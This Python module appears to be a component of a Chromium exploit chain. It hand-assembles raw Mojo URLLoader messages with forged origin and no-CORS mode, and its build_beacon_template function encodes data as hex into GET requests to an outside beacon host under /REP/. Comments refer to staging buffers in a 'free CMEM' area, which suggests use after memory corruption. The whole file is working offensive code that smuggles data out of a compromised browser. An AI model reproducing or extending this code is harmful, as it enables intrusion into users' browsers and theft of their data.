"""Mojo URLLoader wire builders (pure Python stdlib + sibling build_ulr)."""
import struct
from urllib.parse import urlsplit
import build_ulr


def make_origin(w, scheme, host, port):
    st = w.alloc(struct.pack('<II', 40, 0) + b'\x00' * 32, 40)
    s1 = w.string(scheme)
    s2 = w.string(host)
    w.ptr(st + 8, s1)
    w.ptr(st + 16, s2)
    struct.pack_into('<H', w.b, st + 24, port)
    w.u64(st + 32, 0)
    return st


def _make_ulr(method, url_str, body_bytes, length_val, origin_host, origin_port):
    w = build_ulr.Builder(24)
    P = w.alloc(struct.pack('<II', 48, 0) + b'\x00' * 40, 48)
    w.u32(P + 8, 0)
    w.i32(P + 12, 1)
    w.i32(P + 16, 1)
    w.u32(P + 20, 0)
    U = w.alloc(struct.pack('<II', 192, 0) + b'\x00' * 184, 192)
    w.ptr(P + 24, U)
    w.ptr(U + 8, w.string(method))
    w.ptr(U + 16, build_ulr.make_url_struct(w, url_str))
    w.ptr(U + 24, build_ulr.make_sfc_struct(w, origin_host))
    w.ptr(U + 40, make_origin(w, 'http', origin_host, origin_port))
    w.ptr(U + 56, build_ulr.make_url_struct(w, ''))
    w.ptr(U + 64, build_ulr.make_hh_struct(w))
    w.ptr(U + 72, build_ulr.make_hh_struct(w))
    w.i32(U + 80, 0)
    w.i32(U + 84, 0)
    w.i32(U + 88, 4)
    w.i32(U + 92, 0)
    w.i32(U + 96, 1)  # kNoCors
    w.i32(U + 100, 0)
    w.i32(U + 104, 0)
    w.i32(U + 108, 0)
    w.ptr(U + 112, w.string(''))
    RB = w.alloc(struct.pack('<II', 32, 0) + b'\x00' * 24, 32)
    w.ptr(U + 120, RB)
    arrOff = w.alloc(struct.pack('<II', 16, 1) + b'\x00' * 8, 16)
    w.ptr(RB + 8, arrOff)
    DE = w.alloc(struct.pack('<II', 88, 0) + b'\x00' * 80, 88)
    w.ptr(arrOff + 8, DE)
    w.i32(DE + 8, 6)
    w.ptr(DE + 16, w.bytes_arr(body_bytes))
    w.ptr(DE + 24, build_ulr.make_filepath_struct(w))
    w.u32(DE + 48, 0xffffffff)
    w.u32(DE + 56, 0xffffffff)
    w.u64(DE + 64, 0)
    w.u64(DE + 72, length_val)
    w.ptr(DE + 80, build_ulr.make_time_struct(w))
    w.u32(P + 32, 1)
    w.u32(P + 36, 0)
    ta = w.alloc(struct.pack('<II', 16, 0) + b'\x00' * 8, 16)
    w.u32(ta + 8, 0x12345678)
    w.ptr(P + 40, ta)
    body = bytes(w.b[24:w.cur])
    body += b'\x00' * ((8 - len(body) % 8) % 8)
    return build_ulr.hdr_v0(0, 0, 0) + body


def make_ulr_post(url_str, buf_bytes, length_val, origin_host='127.0.0.1', origin_port=8008):
    return _make_ulr('POST', url_str, buf_bytes, length_val, origin_host, origin_port)


def make_ulr_get(url_str, origin_host='127.0.0.1', origin_port=8008):
    return _make_ulr('GET', url_str, b'0', 1, origin_host, origin_port)


def build_beacon_template(beacon_base_url):
    """Build a GET URLLoader Mojo template for hex-beacon GETs to <base>/REP/<hex>.

    Returns (msg_hex, data_off, base_off, msg_len):
      data_off points right after '/REP/' inside the URL string in m (followed by 120 '0' chars).
      base_off is an aligned free CMEM offset used for the staging buffer.
    """
    prefix = beacon_base_url.rstrip('/') + '/REP/'
    url_full = prefix + ('0' * 120)
    sp = urlsplit(beacon_base_url)
    ohost = sp.hostname or '127.0.0.1'
    oport = sp.port or 80
    m = make_ulr_get(url_full, ohost, oport)
    ppos = m.find(prefix.encode('ascii'))
    assert ppos >= 0, 'beacon URL prefix not found in wire message'
    data_off = ppos + len(prefix)
    assert m[data_off:data_off + 120] == b'0' * 120, 'beacon padding not contiguous after data_off'
    base_off = 0x5f0000  # 64KB-aligned free CMEM area (outside CFG/ST_ADDR/PRODS regions)
    return m.hex(), data_off, base_off, len(m)
